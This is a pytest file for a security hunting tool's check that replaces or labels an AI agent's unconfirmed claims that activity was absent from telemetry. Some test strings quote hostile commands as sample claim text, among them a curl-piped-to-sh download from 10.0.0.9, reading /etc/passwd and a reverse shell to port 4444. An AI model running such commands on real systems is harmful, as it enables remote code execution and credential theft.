"""A model's statement that something was absent from the telemetry is never published as the AI's own finding,
and the check never costs the finding, note, hypothesis, link or summary it was written in, nor any observed action
or caveat written beside it."""
from __future__ import annotations

from datetime import timedelta

import pytest

from romulus.agent.absence import (
    LABEL,
    MARKER,
    MIN_WORDS,
    neutralise,
    own_words,
    quoted_spans,
    states_absence,
)
from romulus.agent.admission import (
    ABSENCE_LABELLED_CUT,
    SUMMARY_MAX_CHARS,
    SUMMARY_TRUNCATED,
    AddNoteArgs,
    AgentAdmission,
    FinishSessionArgs,
    OpenHypothesisArgs,
    ProposeFindingArgs,
    ProposeLinkArgs,
    UpdateHypothesisArgs,
    text_limit,
)
from romulus.agent.aliases import AliasBook
from romulus.agent.toolbox import Toolbox
from romulus.config import Settings
from romulus.evidence.typed import Outcome, TypedEvent, fv
from romulus.report.manifest import build_manifest
from tests.test_agent_admission import T, _fixture

# Sentences that are nothing but an absence statement, with made-up subjects: these are replaced by the marker.
SEEN = "No successful session to that host was seen."
LINK = "No recorded link ties the upload to the service."
ANALYSIS = "The stream analysis found no shell indicators."
PURE = (SEEN, LINK, ANALYSIS)
# An absence statement inside a sentence that says more: never cut, the whole text is kept and labelled.
FOUND = "No typed process record was found for these log lines, so this stays a mention."
FACT = "The web account ran whoami on web01 right after the upload."
EDITED = "zero hits or unread records do not confirm an absence"
KEPT = "ROMULUS did not confirm; kept as written and labelled"

ABSENCE = (*PURE, FOUND) + (
    "no outbound flow seen.",
    "No lineage from the service account to the admin shell was observed;",
    "No login from that address has been identified.",
    "No successful session to the cited address was seen.",
    "The cited record shows the upload and no outbound connection was seen.",
    "The lines are plain text only, with no typed process record found.",
    "The host had no outbound connections recorded.",
    "None were found.",
    "Nothing was logged for the account.",
    "The search found nothing.",
    "There is no record of a login from that address.",
    "There were no outbound connections.",
    "The auth log shows no logins after the change.",
    "No evidence of data leaving the host.",
    "No sign of lateral movement.",
    "Nothing suspicious on the host.",
    "No such session exists.",
    "No transfer occurred after the read.",
    "A successful login was not seen.",
    "Outbound traffic was never observed.",
    "The session hasn't been logged.",
    "A second connection did not occur.",
    "The search could not find a parent process.",
    "The lookup didn't find any session.",
    "No observed link joins the two hosts.",
    "no typed link joins the two events, and the parent stayed unresolved.",
    "The file kept its owner, but no content change was observed.",
    "NO SESSION WAS SEEN.",
    "No\u00a0session was seen.",
    # a bare "No <activity>."
    "No lateral movement.",
    "No other logins from that address.",
    "No exfiltration.",
    "No further activity.",
    "No malicious activity.",
    "No sessions appear in the logs.",
)

# What the model writes that is not an absence statement: uncertainty, the hunt's own findings and citations,
# contrasts, labels of an inference, what one record says or lacks, what a lookup returned, and quoted record text.
NOT_ABSENCE = (
    "destination not resolved",
    "the purpose is not established",
    "Its tty means it was attached to a terminal, not a daemon",
    "Not cited by any finding",
    "Not cited by any finding.",
    "Not covered by any existing finding",
    "No deterministic finding cites this record",
    "No deterministic finding cites this record;",
    "No finding covers this event;",
    "No ATT&CK technique is asserted.",
    "No existing finding cites these records.",
    "Agent output, not a deterministic finding",
    "Agent-proposed, not deterministic",
    "No finding covers the exec recorded at 09:15.",
    "Another exec follows a minute later with no finding citing it.",
    "No rule was found for this pattern.",
    "None of the cited records is cited by any finding.",
    "No technique is claimed for it.",
    "The link is inferred from timing and the shared address, not observed.",
    "Inferred, not recorded: the service started the shell.",
    "Whether it completed is not recorded.",
    "Its outcome is not recorded.",
    "The outcome of the connection is not recorded.",
    "The cited request logs no referrer.",
    "The cited record does not carry the target address.",
    "The event has no path entry, so which file was read is unknown.",
    "The lookup returned no records.",
    "No parent link was returned (the tree lookup gave 0 records), so the cause is unproven.",
    "The lookups returned nothing because the budget was spent.",
    "no further hosts searched (the budget ran out).",
    "No log content was read, although the exec was recorded.",
    "Whether the upload led to the shell is not established.",
    "The records kept are partial, so the absence of other connections is not established.",
    "A search with zero results is unresolved, not an absence.",
    "A gap in the records does not show that the login did not occur.",
    "It is unknown whether no session was seen.",
    "The rule was no longer loaded after the change.",
    "The flow had no identified protocol.",
    "It ran without an observed parent.",
    "The parent was not resolved because the lookup was refused.",
    "The failed read does not show what the file held.",
    "A request with no user agent was logged at 14:00.",
    "A request with no referrer logged at 14:00 came from the same address.",
    "A session that returned no data was recorded a minute later.",
    # what one record says
    "The process has no recorded parent.",
    "A root process ran with no logged-in user.",
    "A process with no observed parent ran whoami.",
    "The request has no recorded user agent.",
    "The file does not exist.",
    "Failed logins for an account that does not exist.",
    "The accounts do not exist on the host.",
    "The curl command was not found.",
    "The request was not found (404).",
    "There was no prompt and the session was logged.",
    "The record shows no session id.",
    "The cited record shows no process name.",
    "No process name in the cited record.",
    "The login was not recorded as successful.",
    "The session was not logged out.",
    "The log has no evidence field.",
    # quoted record text
    "The shell printed `nc: command not found` and exited.",
    'The record text reads "no session was found for user" and nothing else.',
    "The reply body was 'No such user was found' with status 404.",
    '"no session was seen for uid 0" is the whole record line.',
    "The record reads \u201cno login was recorded\u201d and carries no time.",
    # field values
    "A syscall record with success=no was observed for pid 4242.",
    "The record (uid 1001, tty none) was logged at 14:00.",
    "The server answered 404 Not Found and the request was logged.",
    "The account ran the id command on web01 at 14:00:01.250 from 10.1.2.3.",
    "The request was seen at 14:00 and the exec was recorded a second later.",
    "No.",
)

# Claims whose absence statement shares its sentence with an observed action, a quoted command or a caveat.
MIXED_CLAIMS = (
    ("Host web01 at 14:00:02. The web account opened a reverse shell to 10.0.0.9:4444, but no parent process was "
    "found."),
    "The web account ran `id; whoami; cat /etc/passwd` on web01 and no output was seen.",
    "On web01 the web account ran /tmp/x.sh; no parent was found, so the origin is unknown.",
    f"{FACT} {FOUND}",
    "The web account read /etc/passwd on web01, and no write was observed.",
)
# Claims with a true statement about one record, or a quoted record, that reads like an absence: stored as written.
RECORD_CLAIMS = (
    "10.0.0.9 tried 40 logins on web01 in two minutes. The accounts do not exist on the host.",
    "The web account ran whoami on web01. The process has no recorded parent.",
    'The log line says "Connection closed. No session was recorded. Bye" and came from sshd on web01.',
    "The shell ran `curl http://10.0.0.9/a.sh | sh; echo no session was found. exit` as the web account.",
)


@pytest.mark.parametrize("sentence", ABSENCE)
def test_a_statement_that_something_was_absent_from_the_telemetry_is_recognised(sentence):
    assert states_absence(sentence)


@pytest.mark.parametrize("sentence", NOT_ABSENCE)
def test_uncertainty_hunt_bookkeeping_record_statements_and_quotes_are_not_absence_statements(sentence):
    assert not states_absence(sentence)
    assert neutralise(sentence, limit=400).text is sentence


def test_a_sentence_that_is_only_an_absence_statement_is_replaced_and_every_other_character_is_kept():
    text = f"The account ran id on web01 at 14:00:01.250 from 10.1.2.3 (e.g. a probe); {SEEN}  It then read b.txt."
    result = neutralise(text, limit=400)
    assert result.text == ("The account ran id on web01 at 14:00:01.250 from 10.1.2.3 (e.g. a probe); "
                           f"{MARKER}  It then read b.txt.")
    assert result.sentences == (SEEN,) and result.changed and not result.labelled
    # a sentence ends where the next begins, so an absence statement never takes its neighbour with it
    assert neutralise(f"It ran on host A. {SEEN} It read b.txt, c.txt, etc. {LINK}", limit=400).text == (
        f"It ran on host A. {MARKER} It read b.txt, c.txt, etc. {MARKER}")
    # a run of absence sentences leaves one marker, and separate runs one each
    run = neutralise(f"First fact here. {SEEN} {LINK}\nSecond fact here. {ANALYSIS}", limit=400)
    assert run.text == f"First fact here. {MARKER}\nSecond fact here. {MARKER}"
    assert run.sentences == (SEEN, LINK, ANALYSIS)
    for sentence in PURE:
        assert neutralise(f"{FACT} {sentence}", limit=400).text == f"{FACT} {MARKER}"


@pytest.mark.parametrize("text", MIXED_CLAIMS)
def test_an_absence_statement_inside_a_longer_sentence_is_never_cut_out_of_it(text):
    result = neutralise(text, limit=400)
    assert result.text == f"{LABEL} {text}" and result.labelled and len(result.sentences) == 1
    assert MARKER not in result.text


def test_one_mixed_sentence_keeps_the_whole_text_even_when_another_is_only_an_absence_statement():
    text = f"{FACT} {SEEN} It then ran id, but no child process was seen."
    result = neutralise(text, limit=400)
    assert result.text == f"{LABEL} {text}" and result.labelled
    assert result.sentences == (SEEN, "It then ran id, but no child process was seen.")


# An absence statement with a clause after it, or a second sentence run into it, beside the same statement alone.
JOINED = (
    ("No outbound connection was seen after the web account ran curl on web01.", "No outbound connection was seen."),
    ("No session was seen before it ran nc to 10.0.0.9.", "No session was seen."),
    ("Nothing else was observed once the shell opened.", "Nothing else was observed."),
    ("No login was seen as the shell started.", "No login was seen."),
    ("No session was seen then the account ran curl.", "No session was seen."),
    ("No session was recorded where the account ran curl.", "No session was recorded."),
    ("No login was seen from the user who ran sudo.", "No login was seen from the user."),
    ("No session was seen for the admin whom the web account impersonated.", "No session was seen for the admin."),
    ("No login was seen for the account whose key was read.", "No login was seen for the account."),
    ("No session was seen.The account ran curl.", "No session was seen."),
    ("No session was seen?it ran curl.", "No session was seen?"),
    ("No login was seen for the account that ran sudo.", "No login was seen for the account."),
    ("No session was seen from the host that sent the upload.", "No session was seen from that host."),
)


@pytest.mark.parametrize(("joined", "alone"), JOINED)
def test_a_clause_after_an_absence_statement_keeps_the_whole_text(joined, alone):
    # the clause can name an observed action: the sentence is never cut, and the whole text is labelled
    assert states_absence(joined) and states_absence(alone)
    result = neutralise(f"{FACT} {joined}", limit=400)
    assert result.text == f"{LABEL} {FACT} {joined}" and result.labelled and result.sentences == (joined,)
    # the same absence statement without the clause is a sentence of its own, and is replaced
    alone_result = neutralise(f"{FACT} {alone}", limit=400)
    assert alone_result.text == f"{FACT} {MARKER}" and not alone_result.labelled


# An absence statement with words before its negative (a subject, an auxiliary), beside the same statement led by
# "No", "There was no" or a finder.
LED = (
    ("A successful login was not seen.", "No successful login was seen."),
    ("Outbound traffic was never observed.", "No outbound traffic was observed."),
    ("A second connection did not occur.", "There was no second connection."),
    ("The search could not find a parent process.", "The search found no parent process."),
    ("The host had no outbound connections recorded.", "The auth log shows no logins from that address."),
)


@pytest.mark.parametrize(("led", "alone"), LED)
def test_words_before_the_negative_keep_the_whole_text(led, alone):
    assert states_absence(led) and states_absence(alone)
    result = neutralise(f"{FACT} {led}", limit=400)
    assert result.text == f"{LABEL} {FACT} {led}" and result.labelled and result.sentences == (led,)
    alone_result = neutralise(f"{FACT} {alone}", limit=400)
    assert alone_result.text == f"{FACT} {MARKER}" and not alone_result.labelled


@pytest.mark.parametrize("text", RECORD_CLAIMS)
def test_record_statements_and_quoted_record_text_are_stored_as_written(text):
    result = neutralise(text, limit=400)
    assert result.text is text and not result.changed


def test_quoted_text_is_never_split_or_read_and_an_unclosed_quote_quotes_the_rest():
    command = "The shell ran `curl http://10.0.0.9/a.sh | sh; echo done. exit` as the web account."
    assert neutralise(f"{command} {SEEN}", limit=400).text == f"{command} {MARKER}"
    assert quoted_spans("a `b; c` d \"e. f\" g 'h; i' j") == [(2, 8), (11, 17), (20, 26)]
    # an apostrophe in a word opens nothing; a single quote without a partner on its line quotes the rest
    assert quoted_spans("the host's log and the users' files") == []
    assert quoted_spans("it said 'done\nand left") == [(8, 22)]
    assert quoted_spans("it ran `id; no login was seen") == [(7, 29)]
    for text in ("It ran `id; no session was seen.", 'It printed "bye. No session was seen.',
                 "It printed \u201cbye. No session was seen.", "The reply body was 'No such user. No session was seen.",
                 "The reply body was \u2018No such user. No session was seen.",
                 "It printed 'bye\nNo session was seen."):
        assert neutralise(text, limit=400).text is text


def test_checked_text_is_unchanged_when_it_is_checked_again():
    for text in (f"First fact is here. {SEEN} Second fact.", f"{SEEN} A second fact is here.", SEEN,
                 f"A first fact is here. {SEEN}", f"{SEEN} {LINK}", f"A first fact is here;{ANALYSIS}",
                 *MIXED_CLAIMS):
        once = neutralise(text, limit=400)
        assert once.changed
        again = neutralise(once.text, limit=400)
        assert again.text == once.text and again.labelled == once.labelled, text
        assert again.text.count(LABEL) <= 1
    assert not states_absence(MARKER) and not states_absence(LABEL)


def test_too_little_of_the_models_own_text_left_keeps_the_whole_text_behind_the_label():
    assert MIN_WORDS == 4
    # an alias, a time, an address and a numbered host name are not the model's own account of anything
    assert own_words("Host web01 at 14:00.") == 2 and own_words("[E1] [E2] [E3].") == 0
    assert own_words("..........") == 0 and own_words(f"{MARKER} E12 10.0.0.9") == 0
    assert own_words("The exec ran on web01.") == 4
    for text in (SEEN, "No lateral movement.", f"Host web01 at 14:00. {SEEN}", f"[E1] [E2] [E3]. {SEEN}",
                 f".......... {SEEN}", f"It ran okay. {SEEN}"):
        result = neutralise(text, limit=400)
        assert result.text == f"{LABEL} {text}" and result.labelled, text
    assert neutralise(f"The exec ran on web01. {SEEN}", limit=400).text == f"The exec ran on web01. {MARKER}"


def test_a_text_whose_markers_do_not_fit_its_limit_is_labelled_so_a_trace_is_always_left():
    short = "No login was seen."
    assert len(MARKER) > len(short)
    fact = "The account ran the id command on web01. " * 9
    text = (fact + short).strip()
    result = neutralise(text, limit=len(text))
    assert result.text == f"{LABEL} {text}" and result.labelled and result.sentences == (short,)
    assert neutralise(text, limit=len(text) + len(MARKER)).text == fact + MARKER
    many = ("Checked the host and its parent. " + "No session was seen. Then it ran again. " * 60)[:2000].strip()
    assert neutralise(many, limit=2000).text.startswith(LABEL)


def test_a_text_that_already_carries_the_label_is_checked_without_it_and_never_labelled_twice():
    body = "The host is fully compromised. No session was seen. Root was obtained."
    result = neutralise(f"{LABEL} {body}", limit=400)
    assert result.text == f"{LABEL} {body}" and result.labelled and result.sentences == ("No session was seen.",)
    plain = f"{LABEL} A plain fact stays here."
    assert neutralise(plain, limit=400).text is plain


PATHOLOGICAL = {
    "no_run": "no " * 40_000, "not_run": "not " * 40_000, "no_was_run": "no was " * 20_000,
    "late_predicate": "no x " * 20_000 + "seen", "there_run": "there is no " * 10_000,
    "found_no_run": "found no " * 12_000, "apostrophes": "'" * 100_000, "double_quotes": '"' * 100_000,
    "backticks": "`" * 100_000, "open_quotes": "' no session was seen " * 5_000, "full_stops": "." * 100_000,
    "stops_then_word": "." * 100_000 + "x", "marks_then_word": "?!." * 30_000 + "x no login was seen",
    "equals_and_spaces": ("=" + " " * 50) * 2_000, "none_and_spaces": ("none" + " " * 50) * 2_000,
    "spaced_stops": ". " * 50_000, "semicolons": ";" * 100_000, "line_breaks": "\n" * 100_000,
    "one_letter_words": "a." * 50_000, "abbreviations": "e.g. " * 20_000, "contractions": "n't" * 30_000,
    "long_word": "no" + "x" * 100_000 + " was seen", "one_word": "x" * 100_000,
    "odd_spaces": "no \u00a0\u200b" * 20_000, "all_absence": "No session was seen. " * 5_000,
    "full_reach": ("no " * 13 + "was seen; ") * 2_000, "curly_singles": "\u2018" * 50_000 + "no login was seen",
    "curly_doubles_open": "\u201c" * 100_000, "curly_doubles_words": "\u201c no session was seen " * 5_000,
    "single_openers": " 'a" * 30_000, "single_openers_lines": " 'a b\n" * 20_000,
    "curly_single_openers": " \u2018a" * 30_000, "backtick_words": "` " * 50_000, "markers": MARKER * 2_000,
    "commas": ", " * 50_000, "mixed_marks": "no session, was seen (and); " * 4_000,
}


@pytest.mark.parametrize("name", sorted(PATHOLOGICAL))
def test_the_check_reads_pathological_input_once(name):
    text = PATHOLOGICAL[name]
    # the work of pairing quote marks is counted, not timed: each character is read by at most two searches
    work: list[int] = []
    spans = quoted_spans(text, work)
    assert work[0] <= 2 * len(text) and all(start < end for start, end in spans)
    result = neutralise(text, limit=len(text) + 100)
    assert isinstance(result.text, str) and isinstance(states_absence(text), bool)
    assert neutralise(result.text, limit=len(text) + 200).text == result.text


def test_an_unclosed_quote_is_paired_once_however_many_marks_follow():
    assert quoted_spans("\u201c" * 100_000) == [(0, 100_000)]
    assert quoted_spans(" 'a" * 30_000) == [(1, 90_000)] and quoted_spans("`" * 7) == [(0, 2), (2, 4), (4, 6), (6, 7)]


def _second_event(repo, admission, event_id="ev2", argv=("whoami",)):
    event = TypedEvent(id=event_id, family="process_exec", ts=T + timedelta(seconds=1), host="web01",
                       outcome=Outcome.success, fields={"process.argv": fv(list(argv), f"fixture:{event_id}")},
                       raw=[], normalizer="test@1")
    repo.save_evidence("h1", [event], {}, None)
    alias = AliasBook(repo, "h1").alias_for("E", event.id)
    admission.issue_aliases(alias)
    return alias


def _agent_findings(repo):
    return sorted(repo.candidates("h1", provenance="agent"), key=lambda row: str(row["created_at"]))


def _stored(repo, result):
    return repo.candidate(AliasBook(repo, "h1").resolve(result["data"]["finding"], {"F"}))


def _proposal(cited, claim, **changes):
    return {"claim": claim, "claim_kind": "execution", "cites": [cited], "lane": "high", "techniques": ["T1059"],
            **changes}


def _as_proposed(stored, lane="high"):
    return (stored["lane"], stored["event_ids"], stored["gate_results"]["_attack"]) == (lane, ["ev2"], ["T1059"])


@pytest.mark.parametrize("sentence", PURE)
def test_a_finding_is_admitted_without_its_absence_sentence_and_is_otherwise_unchanged(tmp_path, sentence):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    result = toolbox.execute("propose_finding", _proposal(
        cited, f"{FACT} {sentence}", rationale=f"The cited record shows the command. {sentence}"))
    assert result["status"] == "complete", result
    data, stored = result["data"], _stored(repo, result)
    # the finding is there, with its lane, cites and techniques as proposed
    assert _as_proposed(stored) and data["lane"] == "high"
    assert stored["provenance"] == "agent" and stored["gate_results"]["_agent_claim_kind"] == "execution"
    # neither published text states the absence, and both say that a sentence was taken out
    assert stored["claim"] == f"{FACT} {MARKER}"
    assert stored["gate_results"]["_agent_rationale"] == f"The cited record shows the command. {MARKER}"
    assert sentence not in str(stored)
    # the stored finding records that its wording was edited (its notes are shown on its page and in the reports)
    notes = stored["gate_results"]["_notes"]
    assert notes == [f"AI wording edited: 1 absence statement removed from the claim; {EDITED}",
                     f"AI wording edited: 1 absence statement removed from the rationale; {EDITED}"]
    # the model is told what was taken out of which field, why, what was stored, and not to send it again
    changes = data["text_changes"]
    assert [(item["field"], item["sentences"], item["action"]) for item in changes["changed"]] == [
        ("claim", [sentence], "removed"), ("rationale", [sentence], "removed")]
    assert changes["changed"][0]["stored_text"] == stored["claim"]
    assert "do not confirm an absence" in changes["why"] and "Nothing was refused" in changes["why"]
    assert changes["why"].endswith("do not call the tool again for it")
    assert "safety_flags" not in data
    assert data["rationale"] == stored["gate_results"]["_agent_rationale"] and data["validation_notes"] == notes


@pytest.mark.parametrize("claim", MIXED_CLAIMS)
def test_a_finding_keeps_the_action_written_beside_an_absence_statement(tmp_path, claim):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    result = toolbox.execute("propose_finding", _proposal(cited, claim))
    assert result["status"] == "complete", result
    stored = _stored(repo, result)
    # nothing is cut: the claim is kept as written behind the label, at its lane, with its cites and techniques
    assert stored["claim"] == f"{LABEL} {claim}" and _as_proposed(stored) and result["data"]["lane"] == "high"
    assert stored["gate_results"]["_notes"] == [
        f"AI wording labelled: the claim contains 1 absence statement {KEPT}"]
    change = result["data"]["text_changes"]["changed"][0]
    assert (change["field"], change["action"], change["stored_text"]) == (
        "claim", "kept as written and labelled", stored["claim"])


@pytest.mark.parametrize("claim", (*RECORD_CLAIMS, f"{FACT} The purpose is not established; destination not resolved."))
def test_a_finding_without_an_absence_statement_is_stored_as_written(tmp_path, claim):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    rationale = "Agent output, not a deterministic finding. No deterministic finding cites this record."
    result = toolbox.execute("propose_finding", _proposal(cited, claim, rationale=rationale))
    assert result["status"] == "complete", result
    stored = _stored(repo, result)
    assert stored["claim"] == claim and stored["gate_results"]["_agent_rationale"] == rationale
    assert stored["gate_results"]["_notes"] == [] and "text_changes" not in result["data"] and _as_proposed(stored)


def test_a_claim_that_is_only_an_absence_statement_is_admitted_labelled_never_empty(tmp_path):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    for number, claim in enumerate((SEEN, "No lateral movement.", f"Host web01 at 14:00. {LINK}")):
        other = _second_event(repo, admission, f"ev{number + 3}") if number else cited
        result = toolbox.execute("propose_finding", _proposal(other, claim, lane="lead"))
        assert result["status"] == "complete", result
        stored = _stored(repo, result)
        assert stored["claim"] == f"{LABEL} {claim}" and stored["lane"] == "lead"
        assert stored["gate_results"]["_notes"] == [
            f"AI wording labelled: the claim contains 1 absence statement {KEPT}"]


def test_the_reports_show_the_edited_finding_and_the_note_that_its_wording_was_changed(tmp_path):
    from romulus.report import markdown
    from tests.test_report import _repo_with_finding

    repo, _cid = _repo_with_finding()
    repo.save_agent_session({"id": "as-test", "hunt_id": "h1", "hypothesis_id": None, "purpose": "investigate",
                             "state": "running", "tool_calls": 0, "summary": "", "started_at": T, "ended_at": None})
    toolbox = Toolbox(repo, "h1", session_id="as-test")
    admission = AgentAdmission(Settings(home=tmp_path), repo, "h1", "as-test")
    admission.register(toolbox)
    cited = _second_event(repo, admission)
    result = toolbox.execute("propose_finding", {
        "claim": f"{FACT} {SEEN}", "claim_kind": "execution", "cites": [cited], "lane": "high",
        "rationale": f"The cited record shows the command. {ANALYSIS}"})
    assert result["status"] == "complete", result
    finding_id = AliasBook(repo, "h1").resolve(result["data"]["finding"], {"F"})
    manifest = build_manifest(repo, "h1", "test")
    reported = next(item for item in manifest["findings"] if item["id"] == finding_id)
    assert reported["claim"] == f"{FACT} {MARKER}"
    assert reported["notes"] == result["data"]["validation_notes"] and len(reported["notes"]) == 2
    manifest["revision"] = {"number": 1, "id": "h1-r1", "supersedes": None}
    rendered = markdown.render(manifest)
    assert "AI wording edited: 1 absence statement removed from the claim" in rendered
    assert "AI absence statement removed: not confirmed by ROMULUS" in rendered
    assert "No successful session" not in rendered and "found no shell indicators" not in rendered


def test_two_proposals_that_differ_only_in_an_absence_sentence_stay_two_findings_at_their_lanes(tmp_path):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    first = toolbox.execute("propose_finding", _proposal(cited, f"{FACT} {SEEN}", lane="lead"))
    second = toolbox.execute("propose_finding", _proposal(cited, f"{FACT} No parent process was found.", lane="high"))
    assert first["status"] == second["status"] == "complete"
    # a finding's identity is the claim as the model wrote it, so the check merges nothing: both are stored, each
    # at the lane it was proposed with, and each result reports the lane that was stored
    assert first["data"]["finding"] != second["data"]["finding"]
    assert (first["data"]["lane"], second["data"]["lane"]) == ("lead", "high")
    assert sorted((row["lane"], row["claim"]) for row in _agent_findings(repo)) == [
        ("high", f"{FACT} {MARKER}"), ("lead", f"{FACT} {MARKER}")]
    assert "already_recorded" not in second["data"]


def test_the_same_claim_proposed_again_at_a_stronger_lane_reports_the_lane_that_is_stored(tmp_path):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    for claim in (FACT, f"{FACT} {SEEN}"):
        other = _second_event(repo, admission, "ev3") if claim != FACT else cited
        first = toolbox.execute("propose_finding", _proposal(other, claim, lane="lead", techniques=[]))
        again = toolbox.execute("propose_finding", _proposal(other, claim, lane="high", techniques=[]))
        assert first["status"] == again["status"] == "complete"
        # the stored finding is not raised, and the result says what is stored, never the lane asked for
        assert again["data"]["finding"] == first["data"]["finding"] and again["data"]["already_recorded"] is True
        assert again["data"]["lane"] == "lead" == _stored(repo, first)["lane"]
        assert "the lane asked for (high) was not applied" in again["data"]["message"]
    assert len(_agent_findings(repo)) == 2 and not repo.agent_notes("h1")


def test_a_proposal_sent_again_lands_on_the_same_finding_whatever_text_is_sent(tmp_path):
    repo, toolbox, admission, _finding, _evidence, _entity = _fixture(tmp_path)
    cited = _second_event(repo, admission)
    first = toolbox.execute("propose_finding", _proposal(cited, f"{FACT} {SEEN}", lane="lead"))
    stored_text = first["data"]["text_changes"]["changed"][0]["stored_text"]
    assert stored_text == f"{FACT} {MARKER}"
    # the original wording again, and the stored text, at the same lane: a note on the same finding at most
    for claim in (f"{FACT} {SEEN}", stored_text):
        again = toolbox.execute("propose_finding", _proposal(cited, claim, lane="lead"))
        assert again["status"] == "complete" and again["data"]["duplicate"] == first["data"]["finding"]
        assert again["data"]["lane"] == "lead"
    # the stored text at a stronger lane: still the same finding, reported as it is stored
    resent = toolbox.execute("propose_finding", _proposal(cited, stored_text, lane="high"))
    assert resent["data"]["finding"] == first["data"]["finding"] and resent["data"]["already_recorded"] is True
    assert resent["data"]["lane"] == "lead"
    assert [row["claim"] for row in _agent_findings(repo)] == [stored_text]

    # a labelled claim: its stored text sent again is the same finding too
    other = _second_event(repo, admission, "ev3")
    mixed = "The web account ran id on web01, but no parent was found."
    labelled = toolbox.execute("propose_finding", _proposal(other, mixed, lane="lead"))
    label_text = labelled["data"]["text_changes"]["changed"][0]["stored_text"]
    assert label_text == f"{LABEL} {mixed}"
    for lane in ("lead", "high"):
        again = toolbox.execute("propose_finding", _proposal(other, label_text, lane=lane))
        assert again["status"] == "complete", again
        assert (again["data"].get("duplicate") or again["data"]["finding"]) == labelled["data"]["finding"]
        assert again["data"]["lane"] == "lead"
    assert [row["claim"] for row in _agent_findings(repo)] == [stored_text, label_text]
    # a labelled text past the claim's limit is refused by the schema, and still adds nothing
    long_claim = ("The web account ran id on web01, but no parent was found " + "in the log " * 31).strip() + "."
    assert 360 < len(long_claim) <= 400
    long_first = toolbox.execute("propose_finding", _proposal(_second_event(repo, admission, "ev4"), long_claim))
    long_text = long_first["data"]["text_changes"]["changed"][0]["stored_text"]
    assert len(long_text) > 400
    refused = toolbox.execute("propose_finding", _proposal(cited, long_text))
    assert refused["status"] == "refused" and len(_agent_findings(repo)) == 3


def test_a_mention_on_raw_records_sent_again_is_one_finding(tmp_path):
    from romulus.agent.safety import injection_flags
    from romulus.evidence.raw_citation import build_raw_record
    from tests.test_report import _repo_with_finding

    repo, _cid = _repo_with_finding()
    repo.save_agent_session({"id": "as-raw", "hunt_id": "h1", "hypothesis_id": None, "purpose": "investigate",
                             "state": "running", "tool_calls": 0, "summary": "", "started_at": T, "ended_at": None})
    hit = {"_index": "idx", "_id": "x1", "_source": {"@timestamp": "2024-11-18T11:00:00Z",
                                                     "event": {"dataset": "camera"}, "message": "a line naming nc"}}
    row = build_raw_record("h1", hit, source_kind="index", time_field="@timestamp", session_id="as-raw",
                           task_id=None, query_digest="q" * 64, query_text="{}", redact=lambda value: value,
                           flagged=injection_flags)
    repo.save_agent_raw_records("h1", [row], max_count=10)
    toolbox = Toolbox(repo, "h1", session_id="as-raw")
    alias = AliasBook(repo, "h1").alias_for("Q", row["id"])
    admission = AgentAdmission(Settings(home=tmp_path), repo, "h1", "as-raw", issued_aliases={alias})
    admission.register(toolbox)

    def propose(claim):
        return toolbox.execute("propose_finding", {"claim": claim, "claim_kind": "mention", "cites": [alias],
                                                   "lane": "lead"})

    base = "A camera log line names the nc tool on cam01."
    first = propose(f"{base} {SEEN}")
    stored_text = first["data"]["text_changes"]["changed"][0]["stored_text"]
    again, resent = propose(f"{base} {SEEN}"), propose(stored_text)
    for result in (again, resent):
        assert result["status"] == "complete" and result["data"]["finding"] == first["data"]["finding"]
        assert result["data"]["already_recorded"] is True and result["data"]["lane"] == "lead"
    assert [item["claim"] for item in repo.candidates("h1", provenance="agent")] == [f"{base} {MARKER}"]


def test_a_proposal_recorded_as_a_note_on_an_existing_finding_is_checked_too(tmp_path):
    repo, toolbox, _admission, finding, evidence, _entity = _fixture(tmp_path)
    result = toolbox.execute("propose_finding", {
        "claim": f"A process execution was observed on web01. {SEEN}", "claim_kind": "execution",
        "cites": [evidence], "lane": "high", "rationale": f"The record shows the exec. {ANALYSIS}"})
    assert result["status"] == "complete" and result["data"]["duplicate"] == finding
    note = repo.agent_notes("h1")[0]
    assert note["text"] == (f"Agent proposal: A process execution was observed on web01. {MARKER} "
                            f"Rationale: The record shows the exec. {MARKER}")
    assert [item["field"] for item in result["data"]["text_changes"]["changed"]] == ["claim", "rationale"]


def test_notes_hypotheses_links_and_summaries_are_checked_and_never_lost(tmp_path):
    repo, toolbox, admission, finding, evidence, entity = _fixture(tmp_path)
    statement = "The web account was used for discovery on web01."

    opened = toolbox.execute("open_hypothesis", {"statement": f"{statement} {SEEN}", "supporting": [finding]})
    assert opened["status"] == "complete", opened
    admission.issue_aliases(opened)
    hypothesis = repo.agent_hypotheses("h1")[0]
    assert hypothesis["statement"] == f"{statement} {MARKER}"
    assert opened["data"]["text_changes"]["changed"][0]["sentences"] == [SEEN]
    # the same statement as written, and the stored statement sent back, are the same hypothesis
    for text in (f"{statement} {SEEN}", f"{statement} {MARKER}"):
        again = toolbox.execute("open_hypothesis", {"statement": text, "supporting": [finding]})
        assert again["data"].get("duplicate") is True and again["data"]["hypothesis"] == opened["data"]["hypothesis"]
    # a statement that only reads the same once checked is another hypothesis: identity is the text as written
    other = toolbox.execute("open_hypothesis", {"statement": f"{statement} {LINK}", "supporting": [finding]})
    assert "duplicate" not in other["data"] and len(repo.agent_hypotheses("h1")) == 2

    updated = toolbox.execute("update_hypothesis", {
        "hypothesis": opened["data"]["hypothesis"], "add_support": [evidence],
        "note": f"The cited exec supports it. {LINK}"})
    assert updated["status"] == "complete", updated
    assert updated["data"]["text_changes"]["changed"][0]["field"] == "note"
    # a note that is nothing but an absence statement is kept and labelled, never refused as blank
    only = toolbox.execute("update_hypothesis", {"hypothesis": opened["data"]["hypothesis"],
                                                 "note": "No opposing record was seen."})
    assert only["status"] == "complete", only
    history = [event["payload"].get("note") for event in repo.agent_hypothesis_events(hypothesis["id"])]
    assert sorted(note for note in history if note) == sorted([
        f"The cited exec supports it. {MARKER}", f"{LABEL} No opposing record was seen."])

    def note_text(result: dict) -> str:
        return next(row["text"] for row in repo.agent_notes("h1") if row["id"] == result["data"]["note_id"])

    noted = toolbox.execute("add_note", {"target": finding, "cites": [evidence],
                                         "text": f"{ANALYSIS} The exec is the only record read."})
